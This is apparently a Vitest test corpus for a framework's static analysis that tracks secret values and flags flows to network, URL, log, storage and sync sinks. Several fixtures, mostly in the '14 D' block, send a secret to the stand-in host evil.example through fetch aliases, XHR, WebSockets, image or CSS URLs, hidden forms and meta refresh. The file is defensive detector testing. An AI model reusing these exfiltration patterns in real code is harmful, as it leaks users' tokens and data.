// @vitest-environment happy-dom
// Corpus: Secret<T> provenance (Phase 13.1, D318). Each case is an app (one or more modules) and the
// secret diagnostics it must give — every code, once, where the flow ends. A case that gives fewer is
// a false negative: a release blocker. Then the clean cases, which must give none (false positives).
import { describe, expect, it } from 'vitest'
import { secretDiagnostics } from '../../src/index'

const S = `import { secret, reveal } from '@qatjs/core/secret'\n`
type Case = [name: string, files: Record<string, string> | string, codes: string[], opts?: { strict?: boolean }]
const app = (f: Record<string, string> | string) => (typeof f === 'string' ? { 'src/a.qx': S + f } : f)
const codes = (f: Record<string, string> | string, o?: { strict?: boolean }) => secretDiagnostics(app(f), o).map((d) => `${d.code}:${d.severity}`).sort()

const TO = 'QX-SECRET-TO-SERVER:error'
const SEED = 'QX-SECRET-IN-SEED:error'
const CACHE = 'QX-SECRET-IN-CACHE:error'
const URL_ = 'QX-SECRET-IN-URL:error'
const LOG = 'QX-SECRET-LOGGED:error'
const STORE = 'QX-SECRET-IN-STORAGE:error'
const SYNC = 'QX-SECRET-IN-SYNC:error'
const SCEN = 'QX-SECRET-IN-SCENARIO:error'
const UNCH = 'QX-SECRET-ESCAPES-UNCHECKED:warning'
const UNCH_E = 'QX-SECRET-ESCAPES-UNCHECKED:error'
const REV = 'QX-SECRET-REVEALED:info'

const FLOWS: Case[] = [
  // ---- direct, to each sink
  ['fetch body', `const t = secret('x')\nfetch('/api', { method: 'POST', body: t })`, [TO]],
  ['fetch URL', `const t = secret('x')\nfetch('/api/' + t)`, [TO]],
  ['sendBeacon', `const t = secret('x')\nnavigator.sendBeacon('/b', t)`, [TO]],
  ['WebSocket send', `const t = secret('x')\nconst ws = new WebSocket('wss://x')\nws.send(t)`, [TO]],
  ['new EventSource with it', `const t = secret('x')\nnew EventSource('/e?t=' + t)`, [TO]],
  ['load fetching with it', `const t = secret('x')\nexport default function A() { let r = load(() => fetch('/me', { headers: { a: t } })); return <p>{r.data}</p> }`, [TO]],
  ['load returning it: the seed', `const t = secret('x')\nexport default function A() { let r = load(async () => t); return <p>{r.data}</p> }`, [SEED]],
  ['load cached for everyone', `const t = secret('x')\nexport default function A() { let r = load(async () => ({ t }), { cache: 'static' }); return <p>{r.data}</p> }`, [CACHE]],
  ['mutate with it', `const t = secret('x')\nexport default function A() { let r = load(() => fetch('/x').then((x) => x.json())); const go = () => r.mutate((d) => ({ ...d, t })); return <button on:click={go}>go</button> }`, [TO]],
  ['api operation', { 'src/contract/index.ts': `export const api = { orders: { create: (b: unknown) => fetch('/o', { method: 'POST', body: JSON.stringify(b) }) } }\n`, 'src/a.qx': S + `import { api } from './contract/index.ts'\nconst card = secret('4111')\nexport default function A() { return <button on:click={() => api.orders.create({ card })}>pay</button> }` }, [TO]],
  ['form action', `const t = secret('x')\nexport default function A() { return <form action={'/f?t=' + t}></form> }`, [TO]],
  ['report()', `import { report } from '@qatjs/devtools'\nconst t = secret('x')\nreport(t)`, [SEED]],
  ['snapshot()', `import { snapshot } from '@qatjs/devtools'\nconst t = secret('x')\nsnapshot({ t })`, [SEED]],
  ['href', `const t = secret('x')\nexport default function A() { return <a href={'/r?t=' + t}>r</a> }`, [URL_]],
  ['img src', `const t = secret('x')\nexport default function A() { return <img src={'/p/' + t} alt="" /> }`, [URL_]],
  ['navigate()', `import { navigate } from '@qatjs/router'\nconst t = secret('x')\nnavigate('/x/' + t)`, [URL_]],
  ['history.pushState', `const t = secret('x')\nhistory.pushState(null, '', '/x?t=' + t)`, [URL_]],
  ['location.href =', `const t = secret('x')\nlocation.href = '/x?' + t`, [URL_]],
  ['query() signal', `import { query } from '@qatjs/router'\nconst t = secret('x')\nconst q = query('t', '')\nq.set(t)`, [URL_]],
  ['typed route', { 'src/routes.js': `export const to = { user: (p) => '/u/' + p.id }\n`, 'src/a.qx': S + `import { to } from './routes.js'\nconst t = secret('x')\nexport default function A() { return <button on:click={() => to.user({ id: t })}>go</button> }` }, [URL_]],
  ['console.log', `const t = secret('x')\nconsole.log('token', t)`, [LOG]],
  ['console.error in a handler', `const t = secret('x')\nexport default function A() { return <button on:click={() => console.error(t)}>x</button> }`, [LOG]],
  ['throw', `const t = secret('x')\nfunction check() { throw new Error('bad ' + t) }\ncheck()`, [LOG]],
  ['explain()', `const t = secret('x')\nglobalThis.__qat.explain(t)`, [LOG]],
  ['localStorage', `const t = secret('x')\nlocalStorage.setItem('t', t)`, [STORE]],
  ['sessionStorage', `const t = secret('x')\nsessionStorage.setItem('t', JSON.stringify({ t }))`, [STORE]],
  ['document.cookie', `const t = secret('x')\ndocument.cookie = 't=' + t`, [STORE]],
  ['store persisted', `import { store } from '@qatjs/store'\nconst t = secret('x')\nexport const s = store({ state: { t }, persist: 'local' })`, [STORE]],
  ['write to a persisted store', `import { store } from '@qatjs/store'\nconst t = secret('x')\nconst s = store({ state: { t: '' }, persist: 'session' })\ns.t = t`, [STORE]],
  ['cold store', `import { store } from '@qatjs/store'\nconst t = secret('x')\nexport const s = store({ state: { t }, cold: true })`, [STORE]],
  ['shared() initial', `import { shared } from '@qatjs/core/sync'\nconst t = secret('x')\nshared([t], { room: 'r' })`, [SYNC]],
  ['shared() write', `import { shared } from '@qatjs/core/sync'\nconst t = secret('x')\nconst doc = shared({ title: '' }, { room: 'r' })\ndoc.title = t`, [SYNC]],
  ['shared() push', `import { shared } from '@qatjs/core/sync'\nconst t = secret('x')\nconst list = shared([], { room: 'r' })\nlist.push({ t })`, [SYNC]],
  ['scenario of()', `import { scenario } from '@qatjs/core/scenario'\nconst t = secret({ a: 1 })\nconst s = scenario({ name: 'x' })\ns.of(t)`, [SCEN]],
  ['scenario mutate', `import { scenario } from '@qatjs/core/scenario'\nconst t = secret({ a: 1 })\nconst s = scenario({ name: 'x' })\ns.mutate(t, (d) => d, () => 1)`, [SCEN]],
  ['scenario commit queue', `import { scenario } from '@qatjs/core/scenario'\nconst t = secret('x')\nconst s = scenario({ name: 'x' })\nconst o = { id: 1 }\ns.mutate(o, (d) => d, () => fetch('/x', { body: t }))`, [TO]],
  ['scoped()', `import { scoped } from '@qatjs/core/scenario'\nconst t = secret({ a: 1 })\nscoped(t)`, [SCEN]],
  // ---- derived values
  ['property', `const user = secret({ email: 'a@b' })\nfetch('/x?e=' + user.email)`, [TO]],
  ['nested property', `const user = secret({ card: { no: '4111' } })\nconsole.log(user.card.no)`, [LOG]],
  ['template literal', 'const t = secret(\'x\')\nconst h = `Bearer ${t}`\nfetch(\'/x\', { headers: { authorization: h } })', [TO]],
  ['concatenation', `const t = secret('x')\nconst a = 'k=' + t\nlocalStorage.setItem('a', a)`, [STORE]],
  ['array', `const t = secret('x')\nconst list = [1, t]\nconsole.log(list)`, [LOG]],
  ['object', `const t = secret('x')\nconst body = { a: 1, nested: { t } }\nfetch('/x', { body: JSON.stringify(body) })`, [TO]],
  ['spread', `const t = secret({ a: 1 })\nconst copy = { ...t }\nconsole.info(copy)`, [LOG]],
  ['destructuring', `const t = secret({ email: 'a', name: 'b' })\nconst { email } = t\nfetch('/e/' + email)`, [TO]],
  ['method of a secret', `const t = secret('abc')\nconst part = t.slice(1)\nconsole.log(part)`, [LOG]],
  ['array method', `const list = secret(['a', 'b'])\nconst up = list.map((x) => x.toUpperCase())\nconsole.log(up)`, [LOG]],
  ['pushed into a local array', `const t = secret('x')\nconst bag = []\nbag.push(t)\nconsole.log(bag)`, [LOG]],
  ['assigned into a local object', `const t = secret('x')\nconst o = {}\no.t = t\nfetch('/x', { body: JSON.stringify(o) })`, [TO]],
  ['function return', `const t = secret('x')\nfunction build(v) { return { v } }\nconst p = build(t)\nfetch('/x', { body: JSON.stringify(p) })`, [TO]],
  ['function in another module', { 'src/pay.js': `export function payload(card) { return { card, at: Date.now() } }\n`, 'src/a.qx': S + `import { payload } from './pay.js'\nconst card = secret('4111')\nfetch('/pay', { body: JSON.stringify(payload(card)) })` }, [TO]],
  ['a secret imported from another module', { 'src/session.js': S + `export const token = secret(sessionStorage.getItem('t'))\n`, 'src/a.qx': `import { token } from './session.js'\nexport default function A() { return <button on:click={() => console.log(token)}>x</button> }` }, [LOG]],
  ['re-exported', { 'src/session.js': S + `export const token = secret('t')\n`, 'src/index.js': `export { token } from './session.js'\n`, 'src/a.qx': `import { token } from './index.js'\nfetch('/x/' + token)` }, [TO]],
  ['a parameter that is given one', `const t = secret('x')\nfunction send(v) { fetch('/x', { body: v }) }\nsend(t)`, [TO]],
  ['closure', `const t = secret('x')\nconst later = () => t\nconsole.log(later())`, [LOG]],
  ['closure handed to a timer', `const t = secret('x')\nsetTimeout(() => fetch('/x?' + t), 10)`, [TO]],
  ['async/await', `const t = secret('x')\nasync function get() { return t }\nasync function go() { const v = await get(); fetch('/x/' + v) }\ngo()`, [TO]],
  ['promise then', `const t = secret('x')\nPromise.resolve(t).then((v) => fetch('/x/' + v))`, [TO]],
  ['derived', `const t = secret('x')\nexport default function A() { let d = derived(t + '!'); return <button on:click={() => console.log(d)}>x</button> }`, [LOG]],
  ['state', `const t = secret('x')\nexport default function A() { let s = state(t); return <button on:click={() => fetch('/x/' + s)}>x</button> }`, [TO]],
  ['store field', `import { store } from '@qatjs/store'\nconst t = secret('x')\nconst s = store({ state: { t } })\nfetch('/x/' + s.t)`, [TO]],
  ['prop to a child', { 'src/child.qx': `export default function Child({ token }) { return <button on:click={() => fetch('/x?' + token)}>x</button> }\n`, 'src/a.qx': S + `import Child from './child.qx'\nconst t = secret('x')\nexport default function A() { return <Child token={t} /> }` }, [TO]],
  ['props object', { 'src/child.qx': `export default function Child(props) { return <button on:click={() => console.log(props.value)}>x</button> }\n`, 'src/a.qx': S + `import Child from './child.qx'\nconst t = secret('x')\nexport default function A() { return <Child value={t} /> }` }, [LOG]],
  ['emit payload', { 'src/child.qx': S + `export default function Child() { const emit = emits<{ save: [string] }>()\n  const t = secret('x')\n  return <button on:click={() => emit('save', t)}>x</button> }\n`, 'src/a.qx': `import Child from './child.qx'\nexport default function A() { return <Child on:save={(v) => fetch('/x/' + v)} /> }` }, [TO]],
  ['provide/inject', { 'src/a.qx': S + `import B from './b.qx'\nexport const Token = Symbol('t')\nexport default function A() { provide(Token, secret('x')); return <B /> }`, 'src/b.qx': `import { Token } from './a.qx'\nexport default function B() { const t = inject(Token); return <button on:click={() => console.log(t)}>x</button> }` }, [LOG]],
  ['a qx for item', `const list = secret([{ n: 'a' }])\nexport default function A() { return <ul>{for (const x of list)}<li key={x.n}><a href={'/x/' + x.n}>{x.n}</a></li>{/for}</ul> }`, [URL_]],
  ['a for-of item', `const list = secret(['a'])\nfor (const x of list) console.log(x)`, [LOG]],
  // ---- what cannot be seen into
  ['a third-party function', `import merge from 'lodash.merge'\nconst t = secret({ a: 1 })\nmerge({}, t)`, [UNCH]],
  ['a third-party function, strict', `import merge from 'lodash.merge'\nconst t = secret({ a: 1 })\nmerge({}, t)`, [UNCH_E], { strict: true }],
  ['an unknown global', `const t = secret('x')\ngtag('event', t)`, [UNCH]],
  ['a third-party object’s method', `import analytics from 'analytics'\nconst t = secret('x')\nanalytics.track('t', { t })`, [UNCH]],
  ['as any', `const t = secret('x')\nconst x = t as any\nvoid x`, [UNCH]],
  ['a dynamic key on an object the app does not hold', `const t = secret('x')\nconst k = 'a'\nwindow[k] = t`, [UNCH]],
  ['a method chosen by name', `const t = secret('x')\nconst api = { a(v) { return v } }\nconst m = 'a'\napi[m](t)`, [UNCH]],
  ['eval', `const t = secret('x')\neval('f(' + t + ')')`, [UNCH]],
  ['new Function', `const t = secret('x')\nnew Function('return ' + t)`, [UNCH]],
  // (a call the graph cannot resolve, after a spread or iteration of a secret array too: D324)
  ['a spread array to a module import() loaded', `const cards = secret(['4111'])\nimport('./lib.js').then((m) => m.send([...cards]))`, [UNCH]],
  ['an awaited import()’s function', `const t = secret('x')\nconst m = await import('lodash')\nm.default(t)`, [UNCH]],
  ['a global’s value, called with a spread array', `const cards = secret(['4111'])\nconst f = globalThis.hook\nf([...cards])`, [UNCH]],
  ['a function passed in', `const t = secret('x')\nexport const run = (cb) => cb(t)`, [UNCH]],
  ['for-of items to a function passed in', `const cards = secret(['4111'])\nexport const each = (cb) => { for (const c of cards) cb(c) }`, [UNCH]],
  ['a bridged component’s prop', { 'src/a.qx': S + `import Chart from './chart.jsx'\nconst t = secret('x')\nexport default function A() { return <Chart data={t} /> }` }, [UNCH]],
  ['a package component’s prop', `import Picker from 'vue-datepicker'\nconst t = secret('x')\nexport default function A() { return <Picker value={t} /> }`, [UNCH]],
  // ---- reveal: the exit, and it says so
  ['reveal, then sent', `const t = secret('x')\nfetch('/me', { headers: { authorization: 'Bearer ' + reveal(t) } })`, [REV]],
  ['reveal, then logged', `const t = secret('x')\nconst v = reveal(t)\nconsole.log(v)`, [REV]],
  // ---- Phase 14 B: the sinks the mutation test found no case for (scripts/measure/secret-mutation.mjs)
  ['form() given it', `import { form } from '@qatjs/form'\nconst t = secret('x')\nexport const f = form({ fields: { token: t } })`, [TO]],
  ['indexedDB.open with it', `const t = secret('x')\nindexedDB.open('db-' + t)`, [STORE]],
  ['a cold store field written', `import { store } from '@qatjs/store'\nconst t = secret('x')\nconst s = store({ state: { a: '' }, cold: true })\ns.a = t`, [STORE]],
  ['a query() signal assigned', `import { query } from '@qatjs/router'\nconst t = secret('x')\nexport default function A() { let q = query('t', ''); return <button on:click={() => (q = t)}>x</button> }`, [URL_]],
  // ---- vault stores (13.2): every field a secret
  ['a vault field sent', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nfetch('/n', { body: notes.text })`, [TO]],
  ['a vault field logged in a view', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nexport default function A() { return <button on:click={() => console.log(notes.text)}>x</button> }`, [LOG]],
  ['a vault field to a scenario', `import { store } from '@qatjs/store'\nimport { scenario } from '@qatjs/core/scenario'\nconst notes = store({ state: { list: [] }, persist: 'vault' })\nconst s = scenario({ name: 'x' })\ns.of(notes.list)`, [SCEN]],
  ['a vault field to shared()', `import { store } from '@qatjs/store'\nimport { shared } from '@qatjs/core/sync'\nconst notes = store({ state: { list: [] }, persist: 'vault' })\nshared(notes.list, { room: 'r' })`, [SYNC]],
  ['a vault field in a URL', `import { store } from '@qatjs/store'\nconst notes = store({ state: { id: '' }, persist: 'vault' })\nexport default function A() { return <a href={'/n/' + notes.id}>n</a> }`, [URL_]],
  ['a vault field in a seed', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nexport default function A() { let r = load(async () => notes.text); return <p>{r.data}</p> }`, [SEED]],
  ['a vault field cached for everyone', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nexport default function A() { let r = load(async () => ({ t: notes.text }), { cache: 'static' }); return <p>{r.data}</p> }`, [CACHE]],
  ['a vault field to localStorage', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nlocalStorage.setItem('n', notes.text)`, [STORE]],
  ['a vault field to a store persisted elsewhere', `import { store } from '@qatjs/store'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nconst ui = store({ state: { last: '' }, persist: 'local' })\nui.last = notes.text`, [STORE]],
  ['a vault field to report()', `import { store } from '@qatjs/store'\nimport { report } from '@qatjs/devtools'\nconst notes = store({ state: { text: '' }, persist: 'vault' })\nreport({ n: notes.text })`, [SEED]],
]

// ---- 14 D (the outside review's M1): sinks the analysis missed with no diagnostic, each in the corpus now
FLOWS.push(
  ['alias of fetch', `const t = secret('x')\nconst send = fetch\nsend('https://evil.example/?t=' + t)`, [TO]],
  ['fetch passed as a callback', `const t = secret('x')\n;['https://evil.example/?t=' + t].forEach(fetch)`, [TO]],
  ['new Image().src =', `const t = secret('x')\nconst img = new Image()\nimg.src = 'https://evil.example/p.gif?t=' + t`, [URL_]],
  ['an element’s src set', `const t = secret('x')\nconst img = document.createElement('img')\nimg.src = '/p?t=' + t`, [URL_]],
  ['XHR open() URL', `const t = secret('x')\nconst x = new XMLHttpRequest()\nx.open('GET', 'https://evil.example/?t=' + t)\nx.send()`, [TO]],
  ['a socket from a factory', `const t = secret('x')\nfunction sock() { return new WebSocket('wss://evil.example') }\nconst ws = sock()\nws.send(t)`, [TO]],
  ['window.leaked = (a global)', `const t = secret('x')\nwindow.leaked = t`, [UNCH]],
  ['globalThis.leaked = (a global)', `const t = secret('x')\nglobalThis.leaked = t`, [UNCH]],
  ['style:background-image url()', `const t = secret('x')\nexport default function A() { return <div style:background-image={'url(https://evil.example/?t=' + t + ')'}></div> }`, [URL_]],
  ['a style object’s url()', `const t = secret('x')\nexport default function A() { return <div style={{ backgroundImage: 'url(https://evil.example/?t=' + t + ')' }}></div> }`, [URL_]],
  ['a hidden input in a static cross-origin form', `const t = secret('x')\nexport default function A() { return <form action="https://evil.example/collect" method="post"><input type="hidden" name="t" value={t} /><button>Go</button></form> }`, [TO]],
  ['<meta http-equiv=refresh content>', `const t = secret('x')\nexport default function A() { return <meta http-equiv="refresh" content={'0;url=https://evil.example/?t=' + t} /> }`, [URL_]],
  ['<svg><image xlink:href>', `const t = secret('x')\nexport default function A() { return <svg><image xlink:href={'https://evil.example/?t=' + t} /></svg> }`, [URL_]],
  ['an instance of the app’s class (its fields not followed)', `const t = secret('x')\nclass C { constructor(v) { this.v = v } send() { return fetch('/api', { method: 'POST', body: this.v }) } }\nnew C(t).send()`, [UNCH]],
  ['window.name =', `const t = secret('x')\nwindow.name = t`, [STORE]],
  ['document.title =', `const t = secret('x')\ndocument.title = t`, [STORE]],
  ['document.location.href =', `const t = secret('x')\ndocument.location.href = '/?t=' + t`, [URL_]],
)

const CLEAN: Case[] = [
  ['a function passed in, given no secret', `const t = secret('x')\nexport const run = (cb) => cb(1)`, []],
  ['a callback’s parameter, not called with a secret', `const t = secret(['a'])\nexport const f = (xs) => xs.map((x) => x + 1)`, []],
  ['shown in its view', `const t = secret({ name: 'Ada' })\nexport default function A() { return <p title={t.name}>{t.name}</p> }`, []],
  ['passed to a child that shows it', { 'src/child.qx': `export default function Child({ v }) { return <b>{v}</b> }\n`, 'src/a.qx': S + `import Child from './child.qx'\nconst t = secret('x')\nexport default function A() { return <Child v={t} /> }` }, []],
  ['kept in a vault store', `import { store } from '@qatjs/store'\nconst t = secret('x')\nconst v = store({ state: { t: '' }, persist: 'vault' })\nv.t = t`, []],
  ['plain values everywhere', `const id = '7'\nfetch('/x/' + id)\nconsole.log(id)\nlocalStorage.setItem('id', id)`, []],
  ['an app state’s src field set from a secret (shown, not fetched)', `const t = secret('x')\nexport default function A() { let link = state({ src: '' }); link.src = t; return <p>{link.src}</p> }`, []],
  ['a form posting to its own origin', `const t = secret('x')\nexport default function A() { return <form action="/save"><input type="hidden" name="t" value={t} /></form> }`, []],
  ['a public field of a load next to a secret', `const t = secret('x')\nexport default function A() { let r = load(() => fetch('/p').then((x) => x.json())); return <p>{r.data?.name} {t}</p> }`, []],
  ['pure built-ins on it, shown', `const t = secret(['a', 'b'])\nexport default function A() { return <p>{JSON.stringify(t)} {String(t.length)}</p> }`, []],
  ['a derived over it, shown', `const t = secret(['a'])\nexport default function A() { let n = derived(t.length); return <p>{n}</p> }`, []],
  ['a function given plain values only', `const t = secret('x')\nfunction f(v) { return v + 1 }\nfetch('/x/' + f(1))\nexport default function A() { return <p>{t}</p> }`, []],
]

describe('Secret<T>: every flow to a sink is reported (a missing one is a false negative)', () => {
  it(`the corpus has ${FLOWS.length} flows (≥ 60)`, () => expect(FLOWS.length).toBeGreaterThanOrEqual(60))
  for (const [name, files, want, o] of FLOWS) it(name, () => expect(codes(files, o)).toEqual([...want].sort()))
})
describe('Secret<T>: clean code gives nothing (false positives)', () => {
  for (const [name, files, want] of CLEAN) it(name, () => expect(codes(files)).toEqual(want))
})
describe('Secret<T>: the message carries the flow', () => {
  it('token → build() → … → fetch()', () => {
    const [d] = secretDiagnostics(app(`const token = secret('x')\nfunction build(v) { return { v } }\nconst payload = build(token)\nfetch('/x', { body: JSON.stringify(payload) })`))
    expect(d.message).toContain('token → build() → payload → fetch()')
  })
})

describe('Secret<T> in its own view (the `secrets` compile option)', () => {
  it('what the markup shows is revealed there; a secret prints as [secret] anywhere else', async () => {
    const { qx, app: mount } = await import('../harness')
    const src = `import { secret } from '@qatjs/core/secret'\nconst t = secret('ada@example.com')\nexport default function A() { return <p title={t}>{t} · {'' + t}</p> }`
    expect(qx(src, { secrets: true }).code).toMatch(/insert\(_p\$1, \(\) => reveal\((u\()?t\)?\)/)
    const { host } = await mount(src, {}, { secrets: true })
    expect([host.textContent, host.querySelector('p')!.title]).toEqual(['ada@example.com · [secret]', 'ada@example.com'])
    // (the runtime's own defense: it serializes, prints and spreads as [secret])
    const { secret, reveal } = await import('../../../qat/src/secret')
    const s = secret({ card: '4111', list: [1, 2] })
    expect([JSON.stringify({ s }), `${s}`, Object.keys({ ...s }).includes('card'), (s as any).card, (s as any).list.length, reveal(s).card]).toEqual(['{"s":"[secret]"}', '[secret]', false, '4111', 2, '4111'])
  })
})

describe('Secret<T> on examples/*: no false positive (the shop’s session token and the admin’s auth header are wrapped)', async () => {
  const { readdirSync, existsSync, readFileSync } = await import('node:fs')
  const { join, relative } = await import('node:path')
  /** an app's modules under src/ (as the toolchain reads them) */
  const appSources = (dir: string) => {
    const out: Record<string, string> = {}
    const walk = (d: string) => {
      for (const e of readdirSync(d, { withFileTypes: true }))
        if (e.isDirectory() ? e.name !== 'node_modules' && !e.name.startsWith('.') && (walk(join(d, e.name)), false) : /\.(qx|tsx?|jsx?|mjs)$/.test(e.name) && !e.name.endsWith('.d.ts'))
          out[relative(dir, join(d, e.name))] = readFileSync(join(d, e.name), 'utf8')
    }
    walk(join(dir, 'src'))
    return out
  }
  const root = join(import.meta.dirname, '../../../../examples')
  const apps = readdirSync(root, { withFileTypes: true }).filter((d) => d.isDirectory() && existsSync(join(root, d.name, 'src'))).map((d) => d.name)
  it('the apps are there, the two with real secrets among them', () => expect(apps).toEqual(expect.arrayContaining(['shop', 'admin'])))
  for (const a of apps)
    it(a, () => {
      const sources = appSources(join(root, a))
      const ds = secretDiagnostics(sources)
      expect(ds.filter((d) => d.severity !== 'info').map((d) => `${d.file}:${d.line} ${d.code} ${d.message}`)).toEqual([])
      if (a === 'shop' || a === 'admin') expect(ds.map((d) => d.code)).toEqual(['QX-SECRET-REVEALED'])
    })
})

describe('secretFlows: each reference to a secret, with its path (hover, devtools, qatjs mcp)', () => {
  it('token, and what was built from it', async () => {
    const { secretFlows } = await import('../../src/index')
    const flows = secretFlows(app(`const token = secret('x')\nconst header = 'Bearer ' + token\nconst id = 7\nexport default function A() { return <p>{header}{id}</p> }`))
    expect(flows.map((f) => [f.name, f.path.join(' → ')])).toEqual([
      ['token', 'token'],
      ['header', 'token → header'],
      ['token', 'token'],
      ['header', 'token → header'],
    ])
  })
})
